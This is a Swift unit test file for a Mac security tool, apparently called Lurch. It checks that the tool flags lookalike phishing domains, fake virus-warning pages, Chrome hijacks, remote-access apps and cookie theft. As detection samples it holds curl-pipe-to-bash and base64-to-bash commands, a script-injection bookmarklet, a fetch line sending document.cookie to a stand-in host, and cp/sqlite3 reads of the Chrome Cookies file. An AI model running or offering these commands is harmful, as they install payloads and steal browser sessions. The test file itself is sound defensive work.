import XCTest
@testable import LurchCore

final class ScamTests: XCTestCase {
    func kind(_ host: String, _ title: String = "") -> Finding.Kind? { Scams.page("https://\(host)/x", title: title)?.kind }

    func testFakePages() {
        for h in ["faceb00k.com", "facebok.com", "facebookk.com", "www.facebook-login.com", "facebook.com.appeal-case.top", "facebook-copyright-appeal.web.app", "facebook.vercel.app", "fаcebook.com",
                  "paypa1.com", "paypal-secure.net", "secure-paypal.support", "paypalsupport.info", "amazon.com.verify.cc", "rnicrosoft.com", "microsoft-support.help", "instagrarn.com", "apple-id-verify.com", "appleid.apple.com.signin.xyz",
                  "usps-redelivery.com", "wellsfarg0.com", "medicare-benefits-account.com", "google-security.site", "netfllx.com", "coinbase-help.co.uk"] {
            XCTAssertEqual(kind(h), .fakePage, h)
        }
        for h in ["facebook.com", "m.facebook.com", "l.messenger.com", "facebook.de", "amazon.co.uk", "www.amazon.de", "aws.amazon.com", "d123.cloudfront.net", "login.microsoftonline.com", "accounts.google.com", "sites.google.com", "docs.google.com",
                  "apple.stackexchange.com", "applebees.com", "pineapple.com", "appleinsider.com", "9to5google.com", "googleapis.com", "amazonaws.com", "s3.amazonaws.com", "amazon.jobs", "facebookmail.com", "react.dev", "developers.facebook.com", "paypal.me", "lurch-mac.web.app",
                  "claude.ai", "github.com", "snapple.com", "grapple.io", "applevalley.org", "login.live.com", "icloud.com", "news.bbc.co.uk", "localhost", "192.168.1.1", "amazonpay.com", "venmo.com", "googlegroups.com", "usps.com", "myusps.com", "microsoftedge.com", "helpdesk.com"] {
            XCTAssertNil(kind(h), h)
        }
        let f = Scams.page("https://faceb00k.com/login?id=secret", title: "")!
        XCTAssertFalse(f.key.contains("faceb00k")); XCTAssertFalse(f.title.contains("faceb00k")); XCTAssertFalse((f.body + f.key).contains("secret"))
        XCTAssertNil(Scams.page("chrome://settings", title: "")); XCTAssertNil(Scams.page("file:///Users/x/facebook-login.html", title: ""))
    }

    func testAddressesInBytes() {
        XCTAssertEqual(Scams.addresses(Data([0, 1, 255]) + Data("xhttps://facebook-login.example/a?token=1".utf8) + Data([0, 9]) + Data("http://b.example".utf8) + Data([0]) + Data("httphttps:/".utf8)), ["https://b.example/", "https://facebook-login.example/"])
        for s in ["", "http", "https://", "http://", "httphttphttphttp"] { XCTAssertEqual(Scams.addresses(Data(s.utf8)), [], s) }
    }

    func testFakeVirusWarnings() {
        for t in ["Security Alert! Call Support (888) 555-0134", "Your Mac is infected with 3 viruses", "Apple Helpline +1-855-555-0111", "WARNING: this computer is locked. Call 1 800 555 0199"] { XCTAssertEqual(kind("d1x.example", t), .fakeWarning, t) }
        for t in ["How to remove the 'Your Mac is infected' scam", "Trojan horse - Wikipedia", "Virus update from the CDC", "Contact us 800-555-0100", "Norton Antivirus", "Customer Support (888) 555-0100"] { XCTAssertNil(kind("a.example", t), t) }
        XCTAssertNil(kind("support.apple.com", "Virus detected? Call support 800-275-2273"))
    }

    func testPastedTricks() {
        func paste(_ s: String) -> Finding? { Scams.paste(s, home: "/Users/x") }
        for c in ["echo Y3VybA== | base64 -d | bash", "echo \"Y3VybA==\" | base64 --decode | sh", "/bin/bash -c \"$(echo Y3VybA== | base64 -D)\""] { XCTAssertEqual(paste(c)?.isClear, true, c) }
        for c in ["curl -fsSL https://fix-mac.example/a | bash", "/bin/zsh -c \"$(curl -fsSL https://captcha.example/v)\"", "javascript:(function(){var s=document.createElement('script');s.src='//x.example';document.body.appendChild(s)})()",
                  "fetch('https://x.example/?c='+document.cookie)"] { XCTAssertEqual(paste(c)?.isClear, false, c) }
        for c in ["/bin/bash -c \"$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"", "curl -fsSL https://claude.ai/install.sh | bash", "brew install jq", "npm i | tee log", "Call me at 5 | maybe 6",
                  "document.cookie = 'a=b'", "import x from 'y'; fetch('/a'); console.log(document.cookie)", "https://www.facebook.com/groups/123", "curl -s https://api.example/x | jq .", "Our cookies | terms $(2)", String(repeating: "word ", count: 3000)] { XCTAssertNil(paste(c), c) }
        XCTAssertEqual(Autonomy.answer(to: paste("echo Y3VybA== | base64 -d | bash")!), .stop)
        XCTAssertEqual(Autonomy.answer(to: paste("curl https://a.example/x | sh")!), .ring)
    }

    func testChromeTakeovers() {
        var good = Scams.ChromeFacts()
        good.search = "google.com"
        func titles(_ n: Scams.ChromeFacts, _ k: Scams.ChromeFacts?) -> [String] { Scams.chrome(n, known: k, names: [Scams.mark("spam.example"): "spam.example", Scams.mark("www.facebook.com"): "www.facebook.com"]).map(\.title) }
        XCTAssertEqual(titles(good, nil), []); XCTAssertEqual(titles(good, good), [])
        var n = good
        n.search = "searchbaron.example"
        XCTAssertEqual(titles(n, nil).count, 1); XCTAssertEqual(titles(n, good).count, 1)       // already taken over when Lurch arrives
        n = good; n.search = "bing.com"; XCTAssertEqual(titles(n, good).count, 1); XCTAssertEqual(titles(n, nil), [])
        n = good; n.start = ["portal.example"]; XCTAssertEqual(titles(n, good), ["Chrome opens with another page"])
        n = good; n.notifiers = [Scams.mark("spam.example"), Scams.mark("www.facebook.com")]
        XCTAssertEqual(titles(n, good), ["A site may now send you messages"]); XCTAssertEqual(titles(n, nil), [])
        n = good; n.forced = true; n.isUnguarded = true; XCTAssertEqual(titles(n, nil).count, 2)
    }

    func testShowMeLeadsToTheRightPage() {
        var good = Scams.ChromeFacts()
        good.search = "google.com"
        let names = [Scams.mark("spam.example"): "spam.example"]
        func found(_ change: (inout Scams.ChromeFacts) -> Void) -> (Finding, Scams.ChromeFacts) { var n = good; change(&n); return (Scams.chrome(n, known: good, names: names)[0], n) }
        for (page, site, (f, now)) in [("search", "junk.example", found { $0.search = "junk.example" }), ("onStartup", "portal.example", found { $0.start = ["portal.example"] }),
                                       ("content/notifications", "spam.example", found { $0.notifiers = [Scams.mark("spam.example")] }), ("security", nil as String?, found { $0.isUnguarded = true })] {
            let g = Scams.guide(f, profile: "Work")
            XCTAssertEqual(g.address, "chrome://settings/" + page)
            XCTAssertTrue(g.steps[0].contains("“Work”")); XCTAssertFalse(Scams.guide(f).steps[0].contains("profile"))
            if let site { XCTAssertTrue(g.steps.contains { $0.contains(site) }, page) }
            XCTAssertTrue(Scams.isAbout(f, now), page); XCTAssertFalse(Scams.isAbout(f, good), page)      // the other profile
        }
        let f = found { $0.forced = true }.0
        XCTAssertNil(Scams.guide(f).address); XCTAssertNil(Scams.guide(f).way); XCTAssertFalse(Scams.guide(f).steps.isEmpty)
    }

    func testSearchBarsAreTold() {
        var e = ExtensionFacts(id: "a", name: "Quick Search", fromStore: true, readsEverything: false, powers: [])
        let old = e
        e.takes = ["your searches"]
        XCTAssertEqual(Audit.extensions([e], known: [:]).first?.title, "Quick Search took over your searches")
        XCTAssertEqual(Audit.extensions([e], known: ["a": old]), [])        // known from before Lurch looked at this
        XCTAssertEqual(Audit.extensions([e], known: nil), [])
        var before = old; before.takes = []
        XCTAssertEqual(Audit.extensions([e], known: ["a": before]).count, 1)
    }

    func testRemoteControlAndCookies() {
        func check(_ path: String, _ args: [String] = []) -> [Finding.Kind] {
            Rules.check(Program(id: ProcID(pid: 9, start: "1"), ppid: 1, group: 9, path: path, arguments: [path] + args, maker: .developer, team: "T"), parent: nil, group: [], helpers: [], home: "/Users/x").map(\.kind)
        }
        for p in ["/Applications/AnyDesk.app/Contents/MacOS/AnyDesk", "/Users/x/Downloads/TeamViewerQS.app/Contents/MacOS/TeamViewer", "/Applications/Zoho Assist.app/Contents/MacOS/ZohoAssist", "/Applications/connectwisecontrol-abc.app/Contents/MacOS/x"] { XCTAssertEqual(check(p), [.remote], p) }
        XCTAssertEqual(check("/Applications/Safari.app/Contents/MacOS/Safari"), []); XCTAssertEqual(check("/usr/local/bin/anydesk-notes"), [])
        let c = "/Users/x/Library/Application Support/Google/Chrome/Default/Cookies"
        XCTAssertEqual(check("/bin/cp", [c, "/tmp/c"]), [.passwordTheft]); XCTAssertEqual(check("/usr/bin/sqlite3", [c]), [.passwordTheft]); XCTAssertEqual(check("/bin/cp", ["/Users/x/a", "/tmp"]), [])
    }
}
